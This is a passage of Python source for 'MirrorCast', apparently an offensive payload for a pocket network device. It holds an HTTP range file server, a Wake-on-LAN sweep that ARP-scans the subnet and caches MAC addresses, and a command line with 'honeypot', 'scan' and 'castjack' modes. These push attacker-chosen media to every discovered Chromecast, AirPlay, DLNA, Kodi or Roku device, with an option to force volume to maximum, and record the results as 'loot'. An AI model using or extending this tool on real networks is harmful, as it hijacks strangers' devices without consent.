    206 for a partial one, and advertises Accept-Ranges so the device knows
    seeking is allowed. Files are served only from inside the media directory.
    """

    server_version = "MirrorCast/" + VERSION
    sys_version = ""
    protocol_version = "HTTP/1.1"
    root_dir = "/"
    loot = None

    def log_message(self, fmt, *args):
        return

    def _resolve(self):
        from urllib.parse import unquote, urlparse
        raw = urlparse(self.path).path
        rel = unquote(raw).lstrip("/")
        root = os.path.realpath(self.root_dir)
        full = os.path.realpath(os.path.join(root, rel))
        # Keep the request inside the media directory (no path traversal).
        if full != root and not full.startswith(root + os.sep):
            return None
        if not os.path.isfile(full):
            return None
        return full

    def _parse_range(self, size):
        """Return (start, end, status) or None for an unsatisfiable range."""
        rng = self.headers.get("Range")
        if not rng:
            return 0, size - 1, 200
        m = re.match(r"\s*bytes=(\d*)-(\d*)\s*$", rng)
        if not m:
            return 0, size - 1, 200
        g1, g2 = m.group(1), m.group(2)
        if g1 == "" and g2 == "":
            return 0, size - 1, 200
        if g1 == "":
            n = int(g2)
            if n <= 0:
                return None
            if n > size:
                n = size
            return size - n, size - 1, 206
        start = int(g1)
        end = int(g2) if g2 != "" else size - 1
        if end >= size:
            end = size - 1
        if start > end or start >= size:
            return None
        return start, end, 206

    def _handle(self, head):
        full = self._resolve()
        if not full:
            self.send_error(404, "Not found")
            return
        try:
            size = os.path.getsize(full)
        except OSError:
            self.send_error(404, "Not found")
            return
        pr = self._parse_range(size)
        if pr is None:
            self.send_response(416)
            self.send_header("Content-Range", "bytes */%d" % size)
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        start, end, status = pr
        length = end - start + 1
        self.send_response(status)
        self.send_header("Content-Type", guess_content_type(full))
        self.send_header("Accept-Ranges", "bytes")
        self.send_header("Content-Length", str(length))
        if status == 206:
            self.send_header("Content-Range", "bytes %d-%d/%d" % (start, end, size))
        self.end_headers()
        if self.loot:
            self.loot.event("serve", src=self.client_address[0],
                            path=self.path, status=status,
                            byte_start=start, byte_end=end, size=size)
        if head:
            return
        try:
            with open(full, "rb") as f:
                f.seek(start)
                remaining = length
                while remaining > 0:
                    chunk = f.read(min(65536, remaining))
                    if not chunk:
                        break
                    self.wfile.write(chunk)
                    remaining -= len(chunk)
        except (BrokenPipeError, ConnectionResetError):
            pass
        except OSError:
            pass

    def do_GET(self):
        self._handle(head=False)

    def do_HEAD(self):
        self._handle(head=True)


def mode_serve(args):
    """Serve one local file over HTTP so LAN devices can stream it.

    Prints two machine-readable lines the payload parses:
      SERVE_URL\t<http url for the file>
      SERVE_READY\t<ip:port>\t<file path>
    then keeps serving until SIGTERM/SIGINT (the payload's stop button).
    """
    from urllib.parse import quote
    ip = interface_ip(args.iface)
    directory = os.path.realpath(args.dir)
    if not os.path.isdir(directory):
        print("ERROR\tmedia directory not found: %s" % directory, flush=True)
        return 1
    fname = os.path.basename(args.file)
    fpath = os.path.join(directory, fname)
    if not os.path.isfile(fpath):
        print("ERROR\tfile not found: %s" % fpath, flush=True)
        return 1

    loot = Loot(args.loot, quiet=True)
    handler = type("Handler", (RangeFileHandler,), {
        "root_dir": directory,
        "loot": loot,
    })

    # Bind on the selected interface IP. Try the requested port first, then a
    # few fallbacks, so a busy port does not kill the feature.
    server = None
    port = args.port
    tried = []
    for candidate in [args.port, args.port + 1, args.port + 2, 8001, 8008, 8800]:
        if candidate in tried or candidate <= 0 or candidate > 65535:
            continue
        tried.append(candidate)
        try:
            server = ThreadingHTTPServer((ip, candidate), handler)
            port = candidate
            break
        except OSError:
            server = None
    if server is None:
        print("ERROR\tcould not bind a port on %s" % ip, flush=True)
        return 1

    url = "http://%s:%d/%s" % (ip, port, quote(fname))
    t = threading.Thread(target=server.serve_forever, daemon=True)
    t.start()
    # The payload reads these two lines to learn the URL and that we are up.
    print("SERVE_URL\t%s" % url, flush=True)
    print("SERVE_READY\t%s:%d\t%s" % (ip, port, fpath), flush=True)
    loot.ui("Serving %s at %s" % (fname, url))
    try:
        while not STOP.is_set():
            time.sleep(0.3)
    except KeyboardInterrupt:
        pass
    try:
        server.shutdown()
        server.server_close()
    except Exception:
        pass
    loot.ui("Media server stopped.")
    return 0


# ---------------------------------------------------------------------------
# entry point
# ---------------------------------------------------------------------------

def wol_packet(mac):
    """Build a Wake-on-LAN magic packet for a MAC (6x 0xFF + 16x the MAC)."""
    clean = mac.replace(":", "").replace("-", "").strip()
    mac_bytes = bytes.fromhex(clean)
    return b"\xff" * 6 + mac_bytes * 16


def _wake_cache_path(args):
    # RAM-backed: /tmp is tmpfs on OpenWrt, so this remembered-MAC list persists
    # while the Pager stays powered on (a DUT that dozed off mid-session still
    # gets woken) but CLEARS automatically on every power-off / reboot. No stale
    # MACs carry across days or across networks.
    return "/tmp/interdimensional_cable/known_macs.txt"


def _load_wake_cache(path):
    """Read remembered MAC<TAB>IP lines. A device seen while awake stays here so
    it can be woken later even once it has dropped out of the live ARP table."""
    macs = {}
    try:
        with open(path) as f:
            for line in f:
                p = line.split()
                if p and p[0].count(":") == 5:
                    macs[p[0].lower()] = p[1] if len(p) > 1 else ""
    except Exception:
        pass
    return macs


def _save_wake_cache(path, macs):
    import os
    try:
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as f:
            for mac, ip in sorted(macs.items()):
                f.write("%s\t%s\n" % (mac, ip))
    except Exception:
        pass


def mode_wake(args):
    """Wake sleeping-but-networked devices: find MACs on the local /24 and send
    them Wake-on-LAN magic packets, so WoL-armed devices power on before a cast.
    This only powers devices ON (a signal they opt into); it disrupts nothing.

    A fully-asleep TV often drops out of the ARP table, so a one-shot sweep never
    sees it. We therefore remember every MAC we have ever seen (known_macs.txt in
    the loot dir) and always wake that list too, send a directed packet to each
    known IP as well as the broadcast, and repeat the burst for lossy Wi-Fi."""
    import subprocess
    ip = interface_ip(args.iface)
    base = ".".join(ip.split(".")[:3])
    macs = {}
    # Prefer an active ARP sweep (finds devices still answering in standby).
    try:
        out = subprocess.run(["arp-scan", "-I", args.iface, "-q", "-N", "-t", "200",
                              "%s.0/24" % base], capture_output=True, text=True,
                             timeout=35).stdout
        for line in out.splitlines():
            p = line.split()
            if len(p) >= 2 and p[0].count(".") == 3 and p[1].count(":") == 5:
                macs[p[1].lower()] = p[0]
    except Exception:
        pass
    # Also fold in the kernel ARP cache.
    try:
        with open("/proc/net/arp") as f:
            for line in f.readlines()[1:]:
                c = line.split()
                if len(c) >= 4 and c[3].count(":") == 5 and c[3] != "00:00:00:00:00:00":
                    macs.setdefault(c[3].lower(), c[0])
    except Exception:
        pass
    live = len(macs)
    # Merge in every device we have remembered from earlier (awake) runs, then
    # persist the union so today's live devices are known next time.
    cache_path = _wake_cache_path(args)
    cached = _load_wake_cache(cache_path)
    for mac, cip in cached.items():
        if mac not in macs or not macs[mac]:
            macs[mac] = cip
    _save_wake_cache(cache_path, macs)

    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
    bcast = "%s.255" % base
    # Build the destination list per MAC once.
    plan = []
    for mac, mip in macs.items():
        try:
            pkt = wol_packet(mac)
        except Exception:
            continue
        dests = [("255.255.255.255", 9), (bcast, 9), (bcast, 7)]
        if mip and mip.count(".") == 3:
            dests += [(mip, 9), (mip, 7)]
        plan.append((pkt, dests))
    # Repeat the whole burst a few times; WoL over Wi-Fi is lossy.
    for _round in range(3):
        for pkt, dests in plan:
            for dest in dests:
                try:
                    sock.sendto(pkt, dest)
                except OSError:
                    pass
        time.sleep(0.4)
    sock.close()
    print("WoL sent to %d device(s) (%d live, %d remembered) on %s.0/24 x3"
          % (len(plan), live, len(cached), base), flush=True)
    return 0


def add_common(parser):
    parser.add_argument("--iface", default="wlan0open", help="interface to use")
    parser.add_argument("--loot", default="/root/loot/mirrorcast", help="loot directory")


def main():
    parser = argparse.ArgumentParser(description="MIRRORCAST engine")
    sub = parser.add_subparsers(dest="mode")

    p_if = sub.add_parser("ifaces", help="list interfaces with IPv4 addresses")

    p_h = sub.add_parser("honeypot", help="start the cast/print honeypot")
    add_common(p_h)
    p_h.add_argument("--http-port", type=int, default=8080)
    p_h.add_argument("--bind-defaults", action="store_true",
                     help="also bind 7000/631 and advertise those ports")
    p_h.add_argument("--name", default="Living Room TV")
    p_h.add_argument("--duration", type=int, default=0,
                     help="seconds to run (0 = until stopped)")

    p_s = sub.add_parser("scan", help="discover cast devices")
    add_common(p_s)
    p_s.add_argument("--seconds", type=int, default=20)
    p_s.add_argument("--json", action="store_true")

    p_c = sub.add_parser("castjack", help="push a media URL to discovered devices")
    add_common(p_c)
    p_c.add_argument("--url", required=True)
    p_c.add_argument("--seconds", type=int, default=20)
    p_c.add_argument("--type", default="auto",
                     choices=["auto", "chromecast", "airplay", "dial", "dlna", "kodi"])
    p_c.add_argument("--app", default="Browser", help="DIAL app name (default Browser)")
    p_c.add_argument("--content-type", default="", help="override media content type")
    p_c.add_argument("--target", default="", help="only this IP")
    p_c.add_argument("--dry-run", action="store_true")

    p_p = sub.add_parser("push", help="push to one already-discovered target")
    add_common(p_p)
    p_p.add_argument("--url", required=True)
    p_p.add_argument("--target", required=True)
    p_p.add_argument("--type", required=True,
                     choices=["chromecast", "airplay", "dial", "dlna", "roku", "kodi"])
    p_p.add_argument("--port", type=int, default=0)
    p_p.add_argument("--name", default="")
    p_p.add_argument("--app", default="Browser")
    p_p.add_argument("--app-url", default="")
    p_p.add_argument("--control-url", default="")
    p_p.add_argument("--content-type", default="")
    p_p.add_argument("--youtube", default="", help="YouTube link/id to play on a Roku target")
    p_p.add_argument("--max-volume", action="store_true", help="slam the device volume to max")
    p_p.add_argument("--dry-run", action="store_true")

    p_v = sub.add_parser("serve", help="serve a local file over HTTP for LAN streaming")
    add_common(p_v)
    p_v.add_argument("--dir", required=True, help="media directory to serve from")
    p_v.add_argument("--file", required=True, help="file name within --dir to expose")
    p_v.add_argument("--port", type=int, default=8000)

    p_wk = sub.add_parser("wake", help="Wake-on-LAN: wake sleeping devices on the LAN")
    add_common(p_wk)

    args = parser.parse_args()

    def on_signal(signum, frame):
        STOP.set()

    signal.signal(signal.SIGINT, on_signal)
    signal.signal(signal.SIGTERM, on_signal)

    if args.mode == "ifaces":
        for name, ip in iface_list():
            print("%s\t%s" % (name, ip))
        return
    if args.mode == "honeypot":
        mode_honeypot(args)
    elif args.mode == "scan":
        mode_scan(args)
    elif args.mode == "castjack":
        mode_castjack(args)
    elif args.mode == "push":
        sys.exit(mode_push(args))
    elif args.mode == "serve":
        sys.exit(mode_serve(args))
    elif args.mode == "wake":
        sys.exit(mode_wake(args))
    else:
        parser.print_help()


if __name__ == "__main__":
    main()
